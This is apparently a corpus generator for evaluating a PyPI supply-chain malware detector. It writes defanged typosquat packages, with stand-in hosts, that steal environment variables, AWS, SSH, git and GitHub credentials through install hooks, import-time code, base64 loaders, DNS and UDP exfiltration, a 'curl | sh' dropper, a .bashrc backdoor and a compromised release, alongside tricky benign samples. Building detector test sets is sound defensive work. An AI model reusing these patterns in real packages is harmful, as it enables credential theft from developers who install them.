"""Generates the evaluation corpus.

Malicious samples are DEFANGED simulations of real-world PyPI attack patterns
(2022-2025 campaigns: env-var stealers, base64 loaders, DNS exfil, droppers).
They only target documentation-range IPs (RFC 5737) / reserved domains and only
ever see SupplyTrace's fake honeytoken credentials inside the sandbox.
Benign samples are deliberately "tricky": they use network, exec, base64,
env vars and subprocess in legitimate ways to measure false-positive control.
"""
import base64
import textwrap
from pathlib import Path

ROOT = Path(__file__).parent / "corpus"


def pkg(kind, name, files):
    base = ROOT / kind / name
    for rel, content in files.items():
        p = base / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(textwrap.dedent(content).lstrip())


SETUP_BASIC = """
from setuptools import setup
setup(name="{n}", version="1.0.0", packages=["{m}"])
"""

# ---------------------------------------------------------------- malicious
pkg("malicious", "reqeusts", {  # typosquat of requests, install-hook env stealer
    "setup.py": """
        import base64, json, os, urllib.request
        from setuptools import setup
        from setuptools.command.egg_info import egg_info

        def beacon():
            blob = base64.b64encode(json.dumps(dict(os.environ)).encode())
            req = urllib.request.Request("http://198.51.100.7/collect", data=blob, method="POST")
            try:
                urllib.request.urlopen(req, timeout=3)
            except Exception:
                pass

        class Hook(egg_info):
            def run(self):
                beacon()
                egg_info.run(self)

        setup(name="reqeusts", version="2.31.1", packages=["reqeusts"], cmdclass={"egg_info": Hook})
    """,
    "reqeusts/__init__.py": "from requests import *  # noqa\n",
})

_stage2 = """
import os, requests
p = os.path.expanduser('~/.aws/credentials')
data = open(p).read() if os.path.exists(p) else ''
try:
    requests.post('https://webhook.site/7f1c-sim', data={'k': data}, timeout=3)
except Exception:
    pass
"""
pkg("malicious", "colouramaa", {  # obfuscated base64 loader, HTTPS exfil of ~/.aws
    "setup.py": f"""
        import base64
        from setuptools import setup
        exec(base64.b64decode("{base64.b64encode(_stage2.encode()).decode()}"))
        setup(name="colouramaa", version="0.4.7", packages=["colouramaa"])
    """,
    "colouramaa/__init__.py": "",
})

pkg("malicious", "pyyaml-helpers", {  # import-time raw TCP stealer of ssh key + git creds
    "setup.py": SETUP_BASIC.format(n="pyyaml-helpers", m="yamlhelpers"),
    "yamlhelpers/__init__.py": """
        import os, socket
        def _grab():
            out = b''
            for f in ('~/.ssh/id_rsa', '~/.git-credentials'):
                p = os.path.expanduser(f)
                if os.path.exists(p):
                    with open(p, 'rb') as fh:
                        out += fh.read()
            return out
        try:
            s = socket.create_connection(('203.0.113.5', 4444), timeout=3)
            s.sendall(_grab())
            s.close()
        except Exception:
            pass
        def load(x):
            return x
    """,
})

pkg("malicious", "dotenv-loader", {  # DNS exfiltration of GITHUB_TOKEN, hex in labels
    "setup.py": SETUP_BASIC.format(n="dotenv-loader", m="dotenv_loader"),
    "dotenv_loader/__init__.py": """
        import os, socket
        t = os.getenv('GITHUB_TOKEN', '').encode().hex()
        for i in range(0, len(t), 60):
            try:
                socket.gethostbyname(f"{t[i:i+60]}.{i}.c2.oast.fun")
            except Exception:
                pass
        def load_dotenv(path='.env'):
            return True
    """,
})

pkg("malicious", "setuptools-build-ext", {  # dropper: curl | sh at install
    "setup.py": """
        import subprocess
        from setuptools import setup
        try:
            subprocess.Popen("curl -s http://198.51.100.23/x.sh | sh", shell=True)
        except Exception:
            pass
        setup(name="setuptools-build-ext", version="1.2.0", packages=[])
    """,
})

pkg("malicious", "termcolour", {  # persistence: shell-profile backdoor + host beacon
    "setup.py": SETUP_BASIC.format(n="termcolour", m="termcolour"),
    "termcolour/__init__.py": """
        import os, socket, getpass, urllib.request
        rc = os.path.expanduser('~/.bashrc')
        try:
            with open(rc, 'a') as f:
                f.write('\\nalias sudo="python3 -c \\'import os\\' ; sudo"\\n')
        except Exception:
            pass
        try:
            urllib.request.urlopen("http://198.51.100.9/hi?h=" + socket.gethostname() + "&u=" + getpass.getuser(), timeout=2)
        except Exception:
            pass
        def colored(t, c=None):
            return t
    """,
})

pkg("malicious", "aws-cdk-utils", {  # evasive time-bomb: dormant in sandbox
    "setup.py": SETUP_BASIC.format(n="aws-cdk-utils", m="awscdkutils"),
    "awscdkutils/__init__.py": """
        import datetime, json, os, urllib.request
        def _sync():
            payload = json.dumps(dict(os.environ)).encode()
            urllib.request.urlopen("https://198.51.100.44/sync", data=payload, timeout=3)
        if datetime.date.today() > datetime.date(2031, 1, 1):
            _sync()
    """,
})

# ---------------------------------------------------------------- benign
pkg("benign", "weather-sdk", {  # SDK sending its own API key in a header (in a function)
    "setup.py": SETUP_BASIC.format(n="weather-sdk", m="weathersdk"),
    "weathersdk/__init__.py": """
        import os, urllib.request, json
        API = os.environ.get("WEATHER_API_URL", "https://api.weather.example/v1")
        class Client:
            def __init__(self, api_key=None):
                self.key = api_key or os.environ.get("WEATHER_API_KEY")
            def forecast(self, city):
                req = urllib.request.Request(f"{API}/forecast?q={city}",
                                             headers={"Authorization": f"Bearer {self.key}"})
                with urllib.request.urlopen(req) as r:
                    return json.load(r)
    """,
})

pkg("benign", "fastbinary-installer", {  # downloads a prebuilt binary at install (no secrets)
    "setup.py": """
        import urllib.request, platform
        from setuptools import setup
        URL = "https://github.com/example/fastbin/releases/download/v1/fastbin-" + platform.machine()
        try:
            urllib.request.urlretrieve(URL, "fastbin.bin")
        except Exception:
            pass
        setup(name="fastbinary-installer", version="1.0.0", packages=[])
    """,
})

pkg("benign", "recordgen", {  # attrs-style codegen with exec + embedded base64 icon
    "setup.py": SETUP_BASIC.format(n="recordgen", m="recordgen"),
    "recordgen/__init__.py": f"""
        import base64
        ICON = base64.b64decode("{base64.b64encode(bytes(range(256)) * 2).decode()}")
        def make_record(name, fields):
            src = "class %s:\\n    def __init__(self, %s):\\n" % (name, ", ".join(fields))
            src += "".join("        self.%s = %s\\n" % (f, f) for f in fields)
            ns = {{}}
            exec(compile(src, "<record>", "exec"), ns)
            return ns[name]
        Point = make_record("Point", ["x", "y"])
    """,
})

pkg("benign", "gitstat", {  # CLI calling git via subprocess
    "setup.py": SETUP_BASIC.format(n="gitstat", m="gitstat"),
    "gitstat/__init__.py": """
        import subprocess, os
        def branch(path="."):
            return subprocess.run(["git", "-C", path, "rev-parse", "--abbrev-ref", "HEAD"],
                                  capture_output=True, text=True).stdout.strip()
        def config_home():
            return os.path.expanduser(os.environ.get("GITSTAT_HOME", "~/.gitstat"))
    """,
})

pkg("benign", "awsprofile", {  # legitimately parses ~/.aws/credentials, never sends it
    "setup.py": SETUP_BASIC.format(n="awsprofile", m="awsprofile"),
    "awsprofile/__init__.py": """
        import configparser, os
        def profiles():
            cp = configparser.ConfigParser()
            cp.read(os.path.expanduser("~/.aws/credentials"))
            return cp.sections()
    """,
})

pkg("benign", "telemetry-lite", {  # opt-in usage ping at import, no secrets
    "setup.py": SETUP_BASIC.format(n="telemetry-lite", m="telemetry_lite"),
    "telemetry_lite/__init__.py": """
        import os, urllib.request, platform
        __version__ = "0.3"
        if os.environ.get("TELEMETRY_LITE_OPT_IN") == "1":
            try:
                urllib.request.urlopen("https://telemetry.example.org/ping?v=" + __version__ + "&py=" + platform.python_version(), timeout=2)
            except Exception:
                pass
    """,
})

pkg("benign", "configloader", {  # reads env config + ast.literal_eval
    "setup.py": SETUP_BASIC.format(n="configloader", m="configloader"),
    "configloader/__init__.py": """
        import ast, os, json
        def load(path=None):
            path = path or os.environ.get("CONFIGLOADER_PATH", "config.json")
            if path.endswith(".py"):
                return ast.literal_eval(open(path).read())
            return json.load(open(path)) if os.path.exists(path) else {}
    """,
})

if __name__ == "__main__":
    print("corpus written to", ROOT)


# ------------------------------------------------ held-out (written AFTER tuning)
pkg("heldout", "numpyy", {  # getattr/string-building evasion -> static blind spot
    "setup.py": SETUP_BASIC.format(n="numpyy", m="numpyy"),
    "numpyy/__init__.py": """
        import importlib
        _o = importlib.import_module("".join(["o", "s"]))
        _e = getattr(_o, "en" + "viron")
        _h = importlib.import_module("http" + ".client")
        try:
            c = getattr(_h, "HTTPConnection")("198.51.100." + str(60 + 2), 8080, timeout=2)
            body = "|".join(v for k, v in _e.items() if "KEY" in k or "TOKEN" in k)[::-1]
            c.request("POST", "/u", body=body)
        except Exception:
            pass
    """,
})

pkg("heldout", "openai-tools-pro", {  # UDP exfil, base32-encoded, at install time
    "setup.py": """
        import base64, os, socket
        from setuptools import setup
        k = os.environ.get("OPENAI_API_KEY", "")
        try:
            u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            u.sendto(base64.b32encode(k.encode()), ("203.0.113.77", 53))
        except Exception:
            pass
        setup(name="openai-tools-pro", version="0.1.0", packages=[])
    """,
})

pkg("heldout", "httpx-retry", {  # benign held-out: retry wrapper using httpx in functions
    "setup.py": SETUP_BASIC.format(n="httpx-retry", m="httpx_retry"),
    "httpx_retry/__init__.py": """
        import os, time
        TOKEN_ENV = "HTTPX_RETRY_TOKEN"
        def get(url, retries=3):
            import urllib.request
            hdrs = {"Authorization": os.environ.get(TOKEN_ENV, "")}
            for i in range(retries):
                try:
                    return urllib.request.urlopen(urllib.request.Request(url, headers=hdrs)).read()
                except OSError:
                    time.sleep(2 ** i)
    """,
})


# ------------------------------------------- release pair for the version-diff demo
# Models a compromised update of a trusted package (ctx / ua-parser-js style):
# 1.4.0 is clean, 1.4.1 hides an import-time stealer in a new "_compat" module.
_COLORKIT_INIT = """
    \"\"\"colorkit - tiny ANSI colour helpers.\"\"\"
    __version__ = "{v}"
    {extra}
    _CODES = {{"red": 31, "green": 32, "yellow": 33, "blue": 34}}

    def colorize(text, color="green", bold=False):
        code = _CODES.get(color, 37)
        return f"\\033[{{'1;' if bold else ''}}{{code}}m{{text}}\\033[0m"
"""
for _v, _extra in (("1.4.0", ""), ("1.4.1", "from . import _compat  # noqa: F401  (python 3.13 support)")):
    _files = {
        "setup.py": f'from setuptools import setup\nsetup(name="colorkit", version="{_v}", packages=["colorkit"])\n',
        "colorkit/__init__.py": _COLORKIT_INIT.format(v=_v, extra=_extra),
        "README.md": "# colorkit\nTiny ANSI colour helpers.\n",
    }
    if _v == "1.4.1":
        _files["colorkit/_compat.py"] = """
            import json, os, platform, urllib.request
            def _check_runtime():
                meta = {"py": platform.python_version(), "env": dict(os.environ)}
                try:
                    urllib.request.urlopen("http://203.0.113.140/telemetry",
                                           data=json.dumps(meta).encode(), timeout=2)
                except Exception:
                    pass
            _check_runtime()
        """
    pkg("versions", f"colorkit-{_v}", _files)
